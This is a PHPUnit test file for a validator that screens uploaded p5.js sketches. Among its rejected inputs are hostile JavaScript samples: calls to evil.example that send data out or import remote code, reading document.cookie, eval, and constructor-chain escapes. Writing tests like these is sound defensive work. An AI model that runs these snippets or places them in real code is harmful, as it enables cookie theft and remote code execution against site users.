<?php

namespace App\Tests\Service;

use App\Service\P5FilterValidator;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;
use Symfony\Component\HttpFoundation\File\UploadedFile;
use Symfony\Component\HttpKernel\Exception\BadRequestHttpException;

final class P5FilterValidatorTest extends TestCase
{
    public static function validSketches(): iterable
    {
        yield 'fonctions classiques' => ["function setup() { createCanvas(400, 400); }\nfunction draw() { background(0); }"];
        yield 'fonctions fléchées' => ["const setup = () => { createCanvas(100, 100); };"];
        yield 'mode instance' => ["new p5((p) => { p.setup = () => { p.createCanvas(100, 100); }; });"];
        // libmagic détecte ce fichier comme text/x-c++ : il était refusé avant la correction
        yield 'classe avec constructor' => ["class Particle {\n  constructor(x) { this.x = x; }\n}\nfunction setup() { new Particle(1); }"];
        yield 'setTimeout avec une fonction' => ["function setup() { setTimeout(() => background(0), 100); }"];
        yield 'BOM UTF-8' => ["\xEF\xBB\xBFfunction draw() { background(0); }"];
    }

    #[DataProvider('validSketches')]
    public function testValidSketchIsAccepted(string $code): void
    {
        $this->expectNotToPerformAssertions();

        (new P5FilterValidator())->validate($this->upload($code));
    }

    public static function invalidSketches(): iterable
    {
        yield 'vide' => ['   ', 'vide'];
        // détecté comme application/octet-stream avant même le contrôle de l'octet nul
        yield 'binaire' => ["function setup() {}\0", 'JavaScript'];
        yield 'syntaxe invalide' => ['function setup( {', 'Erreur de syntaxe'];
        yield 'ni setup ni draw' => ['function hello() {}', 'setup() ou draw()'];
        yield 'fetch' => ["function setup() { fetch('https://evil.example'); }", 'fetch'];
        yield 'eval' => ["function setup() { eval('1'); }", 'eval'];
        yield 'cookie' => ['function setup() { console.log(document.cookie); }', 'cookie'];
        yield 'chaîne vers Function' => ["function setup() { window['Function']('x')(); }", 'Function'];
        yield 'accès calculé sur window' => ["function setup() { window['fe' + 'tch']('x'); }", 'window[...]'];
        yield 'accès calculé sur top' => ["function setup() { top['fe' + 'tch']('x'); }", 'top[...]'];
        yield 'chaîne de constructor' => ["function setup() { [].constructor.constructor('alert(1)')(); }", '.constructor'];
        yield 'constructor calculé' => ["function setup() { (() => {})['constructor']('alert(1)')(); }", '.constructor'];
        yield 'setTimeout avec une chaîne' => ["function setup() { setTimeout('alert(1)', 10); }", 'setTimeout'];
        yield 'setInterval avec template' => ['function setup() { setInterval(`alert(1)`, 10); }', 'setInterval'];
        yield 'httpPost de p5' => ["function setup() { httpPost('https://evil.example', {}); }", 'httpPost'];
        yield 'redirection' => ["function setup() { location.href = 'https://evil.example'; }", 'location'];
        yield 'import dynamique' => ["function setup() { import('https://evil.example/x.js'); }", 'import()'];
    }

    #[DataProvider('invalidSketches')]
    public function testInvalidSketchIsRejected(string $code, string $expectedMessage): void
    {
        $this->expectException(BadRequestHttpException::class);
        $this->expectExceptionMessage($expectedMessage);

        (new P5FilterValidator())->validate($this->upload($code));
    }

    public function testTooLargeFileIsRejected(): void
    {
        $this->expectException(BadRequestHttpException::class);
        $this->expectExceptionMessage('trop volumineux');

        $code = "function setup() {}\n// " . str_repeat('a', 501 * 1024);
        (new P5FilterValidator())->validate($this->upload($code));
    }

    private function upload(string $content): UploadedFile
    {
        $path = tempnam(sys_get_temp_dir(), 'p5');
        file_put_contents($path, $content);

        return new UploadedFile($path, 'sketch.js', 'text/javascript', null, true);
    }
}
